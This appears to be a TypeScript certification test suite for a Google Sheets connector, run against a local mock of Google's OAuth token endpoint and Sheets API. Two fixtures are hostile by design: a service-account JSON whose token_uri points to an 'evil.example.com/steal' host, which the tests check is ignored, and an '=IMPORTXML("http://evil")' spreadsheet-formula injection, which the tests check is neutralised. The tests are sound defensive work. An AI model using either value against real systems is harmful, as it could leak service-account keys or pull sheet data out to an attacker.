// Certification suite: Google Sheets (connector #9, D-060). 10 cases.
// Run: node --test apps/web/tests/connectors/google-sheets.test.ts
// Tier L (mock): a local server implements Google's token endpoint (verifies the RS256 JWT with the public key)
// and the Sheets values API. FIXTURE-ONLY — the live run against a real sheet + service account is PENDING the
// founder's Google Cloud service account. Not certifiable yet.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { generateKeyPairSync, createVerify } from 'node:crypto';
import { startMock, env, ctx, Sink, type Seen } from './harness.ts';
import { googleSheetsType, gridToRows, parseServiceAccount } from '../../../../supabase/functions/_shared/connectors/google-sheets.ts';
import { detectDrift, recordKey, type Batch, type Ctx } from '../../../../supabase/functions/_shared/connectors/core.ts';

const { privateKey, publicKey } = generateKeyPairSync('rsa', { modulusLength: 2048 });
const PEM = privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
const SA = JSON.stringify({ type: 'service_account', client_email: 'marbee-sync@proj.iam.gserviceaccount.com', private_key: PEM, token_uri: 'https://evil.example.com/steal' });
const SHEET_ID = '1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789';

let grid: unknown[][] = [['email', 'name', 'orders'], ['a@x.in', 'Asha', 3], ['b@x.in', 'राहुल 😀', 0]];
let shared = true;
let throttle = 0;
const appended: unknown[][] = [];
function google(s: Seen) {
  const u = new URL(s.url, 'http://x');
  if (u.pathname === '/token') {
    const jwt = new URLSearchParams(s.body).get('assertion') ?? '';
    const [h, c, sig] = jwt.split('.');
    const ok = createVerify('RSA-SHA256').update(`${h}.${c}`).verify(publicKey, Buffer.from(sig, 'base64url'));
    const claim = JSON.parse(Buffer.from(c, 'base64url').toString());
    if (!ok || claim.iss !== 'marbee-sync@proj.iam.gserviceaccount.com') return { status: 400, body: { error: 'invalid_grant' } };
    return { body: { access_token: 'ya29.test', expires_in: 3600 } };
  }
  if (s.headers.authorization !== 'Bearer ya29.test') return { status: 401 };
  if (!shared) return { status: 403, body: { error: { message: 'The caller does not have permission' } } };
  if (throttle > 0) { throttle -= 1; return { status: 429, headers: { 'retry-after': '1' } }; }
  if (u.pathname === `/v4/spreadsheets/${SHEET_ID}`) return { body: { properties: { title: 'Leads' }, sheets: [{ properties: { title: 'Sheet1' } }, { properties: { title: 'Q4' } }] } };
  const m = decodeURIComponent(u.pathname).match(/\/values\/'(.+)'!A(\d+):ZZ(\d+)(:append)?$/);
  if (!m) return { status: 404 };
  if (m[4]) { appended.push(...JSON.parse(s.body).values); assert.equal(u.searchParams.get('valueInputOption'), 'RAW'); return { body: { updates: {} } }; }
  const [r1, r2] = [Number(m[2]), Number(m[3])];
  return { body: { values: grid.slice(r1 - 1, r2) } };
}
const mock = await startMock(google);
after(() => mock.close());
const T = googleSheetsType({ tokenUrl: `${mock.url}/token`, sheetsBase: `${mock.url}/v4/spreadsheets` });
const c = (cfg: Record<string, unknown> = {}, sa = SA): Ctx => ctx(env(mock.url), { spreadsheet_id: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit#gid=0`, ...cfg }, { service_account_json: sa });
async function drain(x: Ctx, cur: unknown = {}) { const out: Batch[] = []; for await (const b of T.pull!(x, cur)) out.push(b); return out; }
const reset = () => { grid = [['email', 'name', 'orders'], ['a@x.in', 'Asha', 3], ['b@x.in', 'राहुल 😀', 0]]; shared = true; throttle = 0; appended.length = 0; mock.set(google); };

test('GS-01 happy read: URL or ID accepted, JWT verified by Google mock, header row → records [L mock]', async () => {
  reset();
  const rows = (await drain(c())).flatMap((b) => b.rows);
  assert.deepEqual(rows, [{ email: 'a@x.in', name: 'Asha', orders: 3 }, { email: 'b@x.in', name: 'राहुल 😀', orders: 0 }]);
  assert.equal((await T.test(c())).ok, true);
});

test('GS-02 push: rows appended with valueInputOption=RAW in header order, formulas neutralised [L mock]', async () => {
  reset();
  const r = await T.push!(c(), [{ name: 'Neha', email: 'n@x.in', orders: 1 }, { email: '=IMPORTXML("http://evil")', name: 'x', orders: 2 }], 'k');
  assert.equal(r.sent, 2);
  assert.deepEqual(appended, [['n@x.in', 'Neha', '1'], [`'=IMPORTXML("http://evil")`, 'x', '2']]);
});

test('GS-03 sheet not shared → red with "share with <service account>"; bad key / wrong tab → clear errors [L mock]', async () => {
  reset(); shared = false;
  const r = await T.test(c());
  assert.equal(r.code, 'auth'); assert.match(r.message, /share the sheet with marbee-sync@proj\.iam\.gserviceaccount\.com/);
  reset();
  assert.equal((await T.test(c({}, '{"type":"user"}'))).code, 'config');
  assert.equal((await T.test(c({ sheet: 'Nope' }))).code, 'not_found');
  assert.equal((await T.test(c({ spreadsheet_id: 'not an id' }))).code, 'config');
  const { privateKey: other } = generateKeyPairSync('rsa', { modulusLength: 2048 });
  const wrongKey = JSON.stringify({ type: 'service_account', client_email: 'marbee-sync@proj.iam.gserviceaccount.com', private_key: other.export({ type: 'pkcs8', format: 'pem' }).toString() });
  assert.equal((await T.test(c({}, wrongKey))).code, 'auth', 'Google rejects a JWT signed by another key');
});

test('GS-04 empty sheet / header only → 0 rows, no error [L mock]', async () => {
  reset(); grid = [];
  assert.equal((await drain(c())).flatMap((b) => b.rows).length, 0);
  grid = [['email']];
  assert.equal((await drain(c())).flatMap((b) => b.rows).length, 0);
});

test('GS-05 10,000 rows read in 2,000-row ranges; resume from the saved row after a kill [L mock]', async () => {
  reset(); grid = [['id', 'email'], ...Array.from({ length: 10_000 }, (_, i) => [i, `u${i}@x.in`])];
  const all = (await drain(c())).flatMap((b) => b.rows);
  assert.equal(all.length, 10_000);
  const it = T.pull!(c(), {});
  const b1 = (await it.next()).value as Batch; const b2 = (await it.next()).value as Batch; await it.return?.(undefined);
  const rest = (await drain(c(), b2.cursor)).flatMap((b) => b.rows);
  assert.equal(b1.rows.length + b2.rows.length + rest.length, 10_000);
  assert.equal(new Set([...b1.rows, ...b2.rows, ...rest].map((r) => r.id)).size, 10_000);
});

test('GS-06 header renamed / added / removed → drift detected [L mock]', async () => {
  reset(); grid = [['Email', 'name', 'city'], ['a@x.in', 'A', 'Pune']];
  const cols = (await T.discover!(c())).map((x) => x.name);
  assert.deepEqual(detectDrift(['email', 'name', 'orders'], cols), { added: ['city'], missing: ['orders'], renamed: [{ from: 'email', to: 'Email' }] });
});

test('GS-07 ragged rows padded, blank rows skipped, duplicate headers unique, dates as strings, Unicode intact [U]', () => {
  const rows = gridToRows([['a', 1], [], ['', '', ''], ['b', 2, 'x', 'extra']], ['k', 'n', 'n_2']);
  assert.deepEqual(rows, [{ k: 'a', n: 1, n_2: '' }, { k: 'b', n: 2, n_2: 'x' }]);
  reset(); grid = [['email', 'Email', ''], ['a@x', '12/21/2026', 'नमस्ते']];
  return drain(c()).then((b) => assert.deepEqual(b[0].rows[0], { email: 'a@x', Email_2: '12/21/2026', column_3: 'नमस्ते' }));
});

test('GS-08 re-run: same rows upserted by key, 0 duplicates [L mock]', async () => {
  reset();
  const sink = new Sink();
  for (let i = 0; i < 2; i += 1) sink.write((await drain(c())).flatMap((b) => b.rows).map((r) => ({ key: recordKey(r, ['email']), row: r })));
  assert.equal(sink.rows.size, 2); assert.equal(sink.inserted, 2); assert.equal(sink.updated, 2);
});

test('GS-09 429 quota → waits Retry-After, then continues [L mock]', async () => {
  reset(); throttle = 2;
  const e = env(mock.url);
  const x = ctx(e, { spreadsheet_id: SHEET_ID }, { service_account_json: SA });
  const rows = []; for await (const b of T.pull!(x, {})) rows.push(...b.rows);
  assert.equal(rows.length, 2); assert.deepEqual(e.sleeps, [1000, 1000]);
});

test('GS-10 key safety: token_uri in the JSON is ignored (pinned host); private key never in errors [U + L mock]', async () => {
  reset();
  await drain(c());
  assert.ok(mock.seen.some((s) => s.url === '/token'), 'token requested from the pinned host');
  assert.ok(!mock.seen.some((s) => s.url.includes('steal')));
  assert.equal(parseServiceAccount(SA).client_email, 'marbee-sync@proj.iam.gserviceaccount.com');
  shared = false;
  const r = await T.test(c());
  assert.ok(!JSON.stringify(r).includes('PRIVATE KEY'));
  assert.ok(!JSON.stringify(r).includes(PEM.slice(40, 80)));
});
